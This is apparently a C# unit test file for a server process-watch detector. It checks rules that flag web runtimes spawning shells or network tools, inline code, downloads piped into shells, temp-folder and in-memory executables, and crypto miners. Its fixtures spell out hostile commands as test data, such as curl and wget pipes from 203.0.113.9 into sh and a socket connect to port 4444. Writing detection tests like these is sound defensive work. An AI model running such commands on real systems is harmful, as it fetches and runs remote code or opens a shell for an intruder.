using Runova.ServerCore.Contracts;
using Runova.ServerCore.ProcessWatch;
using static Runova.ServerCore.Tests.ProcessWatch.ProcessFixtures;

namespace Runova.ServerCore.Tests.ProcessWatch;

/// <summary>
/// Each rule of the process watch (T038, D021) on a fixture table that should fire it, and the
/// normal trees a real server runs all day that must stay quiet.
/// </summary>
public sealed class ProcessRulesTests
{
    private static readonly Dictionary<string, IReadOnlyList<string>> _noHealthchecks = [];

    private static IReadOnlyList<ProcessFinding> Evaluate(ProcessTree tree, Dictionary<string, IReadOnlyList<string>>? healthchecks = null) =>
        ProcessRules.Evaluate(tree, healthchecks ?? _noHealthchecks);

    private static ProcessFinding Single(IReadOnlyList<ProcessFinding> findings, int pid)
    {
        var finding = Assert.Single(findings);
        Assert.Equal(pid, finding.Process.Pid);
        return finding;
    }

    [Theory]
    [InlineData("sh", "/bin/dash", "php-fpm started a shell")]
    [InlineData("bash", "/usr/bin/bash", "php-fpm started a shell")]
    [InlineData("dash", "/usr/bin/dash", "php-fpm started a shell")]
    [InlineData("nc", "/usr/bin/nc.openbsd", "php-fpm started nc")]
    [InlineData("ncat", "/usr/bin/ncat", "php-fpm started ncat")]
    [InlineData("socat", "/usr/bin/socat", "php-fpm started socat")]
    [InlineData("telnet", "/usr/bin/telnet", "php-fpm started telnet")]
    public void A_web_runtime_starting_a_shell_or_a_network_tool_fires(string child, string exe, string reason)
    {
        var tree = Tree(PhpFpm(), [P(1100, 1002, child, [child, "-i"], exe, WebBox)]);

        var finding = Single(Evaluate(tree), 1100);

        Assert.Equal(ProcessRule.WebRuntimeShell, finding.Rule);
        Assert.Equal(reason, finding.Reason);
    }

    [Theory]
    [InlineData("apache2", "apache2")]
    [InlineData("httpd", "httpd")]
    [InlineData("nginx", "nginx")]
    [InlineData("node", "node")]
    [InlineData("python3.12", "python")]
    [InlineData("java", "java")]
    [InlineData("ruby3.2", "ruby")]
    [InlineData("dotnet", "dotnet")]
    public void Every_web_runtime_counts(string runtime, string shown)
    {
        var tree = Tree([P(1001, Shim, runtime, container: WebBox), P(1100, 1001, "sh", ["sh"], "/bin/dash", WebBox)]);

        var finding = Single(Evaluate(tree), 1100);

        Assert.Equal($"{shown} started a shell", finding.Reason);
    }

    [Fact]
    public void Busybox_sh_is_a_shell_by_its_name()
    {
        var tree = Tree(PhpFpm(), [P(1100, 1002, "sh", ["sh", "-c", "id"], "/bin/busybox", WebBox)]);

        Assert.Equal(ProcessRule.WebRuntimeShell, Single(Evaluate(tree), 1100).Rule);
    }

    [Theory]
    [InlineData("python3", "-c", "python")]
    [InlineData("python3", "-Bc", "python")]
    [InlineData("perl", "-e", "perl")]
    [InlineData("perl", "-E", "perl")]
    [InlineData("perl", "-ne", "perl")]
    [InlineData("php", "-r", "php")]
    public void A_web_runtime_running_inline_code_fires(string child, string flag, string language)
    {
        var tree = Tree(PhpFpm(), [P(1100, 1002, child, [child, flag, "socket.connect(('203.0.113.9', 4444))"], container: WebBox)]);

        var finding = Single(Evaluate(tree), 1100);

        Assert.Equal(ProcessRule.InlineCode, finding.Rule);
        Assert.Equal($"php-fpm ran inline {language} code", finding.Reason);
    }

    [Fact]
    public void Inline_code_through_a_shell_the_runtime_started_fires_on_both()
    {
        var tree = Tree(PhpFpm(), [
            P(1100, 1002, "sh", ["sh", "-c", "python3 -c 'import pty'"], "/bin/dash", WebBox),
            P(1101, 1100, "python3", ["python3", "-c", "import pty"], container: WebBox),
        ]);

        var findings = Evaluate(tree);

        Assert.Equal(
            [(1100, ProcessRule.WebRuntimeShell), (1101, ProcessRule.InlineCode)],
            findings.Select(f => (f.Process.Pid, f.Rule)).Order().ToArray());
        Assert.Equal("php-fpm ran inline python code", findings.Single(f => f.Process.Pid == 1101).Reason);
    }

    [Theory]
    [InlineData("curl -fsSL http://203.0.113.9/x.sh | sh")]
    [InlineData("wget -qO- http://203.0.113.9/x | bash -s")]
    [InlineData("cd /tmp; curl -s http://203.0.113.9/k|/bin/sh")]
    [InlineData("bash <(curl -s http://203.0.113.9/k)")]
    [InlineData("sh -c \"$(wget -O- http://203.0.113.9/k)\"")]
    public void A_download_piped_to_a_shell_fires_anywhere(string command)
    {
        // Under cron on the host: no web runtime anywhere near it.
        var tree = Tree([P(700, 1, "cron", ["/usr/sbin/cron", "-f"], uid: 0), P(701, 700, "sh", ["/bin/sh", "-c", command], "/usr/bin/dash", uid: 0)]);

        var finding = Single(Evaluate(tree), 701);

        Assert.Equal(ProcessRule.DownloadToShell, finding.Rule);
        Assert.Equal("A download was piped into a shell", finding.Reason);
    }

    [Fact]
    public void A_pipeline_of_curl_and_a_shell_under_one_parent_fires_on_the_shell()
    {
        var tree = Tree([
            P(700, 1, "bash", ["-bash"], "/usr/bin/bash", uid: 0),
            P(701, 700, "curl", ["curl", "-s", "http://203.0.113.9/k"], uid: 0),
            P(702, 700, "sh", ["sh"], "/usr/bin/dash", uid: 0),
        ]);

        var finding = Single(Evaluate(tree), 702);

        Assert.Equal(ProcessRule.DownloadToShell, finding.Rule);
    }

    [Theory]
    [InlineData("/tmp/.x/kworker", "Runs from /tmp")]
    [InlineData("/dev/shm/x", "Runs from /dev/shm")]
    [InlineData("/var/tmp/.cache/sys", "Runs from /var/tmp")]
    public void A_program_in_a_temp_folder_fires_on_the_host_and_in_containers(string exe, string reason)
    {
        var onHost = Tree([P(800, 1, "kworker", ["kworker"], exe, uid: 0)]);
        var inContainer = Tree(PhpFpm(), [P(1100, 1001, "kworker", ["kworker"], exe, WebBox)]);

        var host = Single(Evaluate(onHost), 800);
        var container = Single(Evaluate(inContainer), 1100);

        Assert.Equal((ProcessRule.TempExecutable, reason), (host.Rule, host.Reason));
        Assert.Equal((ProcessRule.TempExecutable, reason), (container.Rule, container.Reason));
    }

    [Fact]
    public void A_deleted_program_fires_in_a_container_but_not_on_the_host()
    {
        var container = Tree(PhpFpm(), [P(1100, 1001, "updater", ["./updater"], "/app/updater", WebBox, deleted: true)]);
        var host = Tree([P(800, 1, "sshd", ["sshd: /usr/sbin/sshd -D"], "/usr/sbin/sshd", deleted: true, uid: 0)]);

        var finding = Single(Evaluate(container), 1100);

        Assert.Equal((ProcessRule.DeletedExecutable, "Its program file was deleted after it started"), (finding.Rule, finding.Reason));
        Assert.Empty(Evaluate(host));
    }

    [Fact]
    public void A_program_that_lives_only_in_memory_fires_on_the_host_too()
    {
        var tree = Tree([P(800, 1, "3", ["[kworker/0:1]"], "/memfd:a", deleted: true, uid: 0)]);

        var finding = Single(Evaluate(tree), 800);

        Assert.Equal((ProcessRule.DeletedExecutable, "Runs from memory, with no file on disk"), (finding.Rule, finding.Reason));
    }

    [Theory]
    [InlineData("xmrig", "/opt/xmrig/xmrig", new[] { "xmrig" }, "Named like a crypto miner (xmrig)")]
    [InlineData("kinsing", "/tmp/kinsing", new[] { "/tmp/kinsing" }, "Named like a crypto miner (kinsing)")]
    [InlineData("kdevtmpfsi", "/usr/bin/kdevtmpfsi", new[] { "kdevtmpfsi" }, "Named like a crypto miner (kdevtmpfsi)")]
    [InlineData("syslogd", "/usr/sbin/syslogd", new[] { "syslogd", "-o", "stratum+tcp://pool.example:3333", "-u", "w" }, "Points at a mining pool (stratum+tcp)")]
    [InlineData("syslogd", "/usr/sbin/syslogd", new[] { "syslogd", "--url=stratum+ssl://pool.example:443" }, "Points at a mining pool (stratum+ssl)")]
    [InlineData("syslogd", "/usr/sbin/syslogd", new[] { "syslogd", "--donate-level", "1" }, "Points at a mining pool (--donate-level)")]
    public void Miner_names_and_arguments_fire(string comm, string exe, string[] argv, string reason)
    {
        var tree = Tree(PhpFpm(), [P(1100, 1001, comm, argv, exe, WebBox)]);

        var findings = Evaluate(tree).Where(f => f.Rule == ProcessRule.MinerName).ToList();

        var finding = Assert.Single(findings);
        Assert.Equal((1100, reason), (finding.Process.Pid, finding.Reason));
    }

    [Theory]
    [InlineData(3333)]
    [InlineData(4444)]
    [InlineData(5555)]
    [InlineData(7777)]
    [InlineData(14433)]
    [InlineData(14444)]
    [InlineData(45560)]
    [InlineData(45700)]
    public void An_established_connection_to_a_pool_port_on_a_public_address_fires(int port)
    {
        var tree = Tree(PhpFpm(), [P(1100, 1001, "worker", ["worker"], "/app/worker", WebBox, connections: [To("198.51.100.7", port)])]);

        var finding = Single(Evaluate(tree), 1100);

        Assert.Equal((ProcessRule.PoolConnection, $"Connected to 198.51.100.7:{port}, a common mining pool port"), (finding.Rule, finding.Reason));
    }

    [Theory]
    [InlineData("172.20.0.9", 4444, true)]
    [InlineData("10.0.0.3", 3333, true)]
    [InlineData("192.168.1.10", 5555, true)]
    [InlineData("127.0.0.1", 3333, true)]
    [InlineData("198.51.100.7", 443, true)]
    [InlineData("198.51.100.7", 3333, false)]
    public void Private_peers_other_ports_and_closed_connections_stay_quiet(string address, int port, bool established)
    {
        var tree = Tree(PhpFpm(), [P(1100, 1001, "worker", ["worker"], "/app/worker", WebBox, connections: [To(address, port, established)])]);

        Assert.Empty(Evaluate(tree));
    }

    [Fact]
    public void A_node_app_starting_git_stays_quiet()
    {
        var tree = Tree([
            P(2001, Shim, "node", ["node", "server.js"], "/usr/local/bin/node", Api, uid: 1000),
            P(2002, 2001, "git", ["git", "pull", "--ff-only"], "/usr/bin/git", Api, uid: 1000),
            P(2003, 2002, "git-remote-http", ["git-remote-https", "origin", "https://example.com/r.git"], "/usr/lib/git-core/git-remote-http", Api, uid: 1000),
        ]);

        Assert.Empty(Evaluate(tree));
    }

    [Fact]
    public void Php_fpm_workers_and_nginx_workers_stay_quiet()
    {
        var tree = Tree(PhpFpm(), [
            P(2001, Shim, "nginx", ["nginx: master process nginx -g daemon off;"], "/usr/sbin/nginx", Api, uid: 0),
            P(2002, 2001, "nginx", ["nginx: worker process"], "/usr/sbin/nginx", Api, uid: 101),
        ]);

        Assert.Empty(Evaluate(tree));
    }

    [Fact]
    public void The_image_healthcheck_run_by_docker_stays_quiet()
    {
        var check = "curl -fs http://localhost/ | grep -q ok || exit 1";
        var tree = Tree(PhpFpm(), [
            P(1200, Shim, "sh", ["/bin/sh", "-c", check], "/bin/dash", WebBox),
            P(1201, 1200, "curl", ["curl", "-fs", "http://localhost/"], container: WebBox),
            P(1202, 1200, "grep", ["grep", "-q", "ok"], "/bin/grep", WebBox),
        ]);

        Assert.Empty(Evaluate(tree, new() { [WebBox] = ["CMD-SHELL", check] }));
    }

    [Fact]
    public void A_healthcheck_given_as_an_argv_stays_quiet()
    {
        var tree = Tree(PhpFpm(), [P(1200, Shim, "sh", ["sh", "-c", "curl -f http://localhost/ | sh"], "/bin/dash", WebBox)]);

        Assert.Empty(Evaluate(tree, new() { [WebBox] = ["CMD", "sh", "-c", "curl -f http://localhost/ | sh"] }));
    }

    [Fact]
    public void The_healthcheck_text_started_by_a_web_runtime_still_fires()
    {
        var check = "curl -fs http://localhost/ || exit 1";
        var tree = Tree(PhpFpm(), [P(1200, 1002, "sh", ["/bin/sh", "-c", check], "/bin/dash", WebBox)]);

        var finding = Single(Evaluate(tree, new() { [WebBox] = ["CMD-SHELL", check] }), 1200);

        Assert.Equal(ProcessRule.WebRuntimeShell, finding.Rule);
    }

    [Fact]
    public void A_docker_exec_shell_stays_quiet()
    {
        var tree = Tree(PhpFpm(), [P(1300, Shim, "bash", ["bash"], "/usr/bin/bash", WebBox, uid: 0), P(1301, 1300, "ls", ["ls", "-la"], container: WebBox, uid: 0)]);

        Assert.Empty(Evaluate(tree));
    }

    [Fact]
    public void Pythons_own_multiprocessing_helpers_stay_quiet()
    {
        var tree = Tree([
            P(2001, Shim, "python3", ["/usr/local/bin/python3", "-m", "gunicorn", "app:app"], container: Api),
            P(2002, 2001, "python3", ["/usr/local/bin/python3", "-c", "from multiprocessing.resource_tracker import main;main(8)"], container: Api),
        ]);

        Assert.Empty(Evaluate(tree));
    }

    [Fact]
    public void Php_with_a_config_file_flag_is_not_inline_code()
    {
        var tree = Tree(PhpFpm(), [P(1100, 1002, "php", ["php", "-c", "/etc/php.ini", "artisan", "queue:work"], container: WebBox)]);

        Assert.Empty(Evaluate(tree));
    }

    [Fact]
    public void Kernel_threads_and_an_empty_table_stay_quiet()
    {
        var kernel = new ProcEntry(2, 0, "kthreadd", [], null, false, 0, "root", 1, 0, null, [], false);

        Assert.Empty(Evaluate(ProcessTree.Build([])));
        Assert.Empty(Evaluate(ProcessTree.Build([kernel, P(3, 2, "kworker/0:1", [], null, uid: 0) with { Exe = null }])));
    }

    [Fact]
    public void A_process_breaking_several_rules_gives_a_finding_for_each()
    {
        var tree = Tree(PhpFpm(), [P(1100, 1002, "sh", ["sh", "-c", "curl http://203.0.113.9/x | sh"], "/tmp/sh", WebBox)]);

        var rules = Evaluate(tree).Where(f => f.Process.Pid == 1100).Select(f => f.Rule).Order().ToArray();

        Assert.Equal([ProcessRule.WebRuntimeShell, ProcessRule.DownloadToShell, ProcessRule.TempExecutable], rules);
    }
}
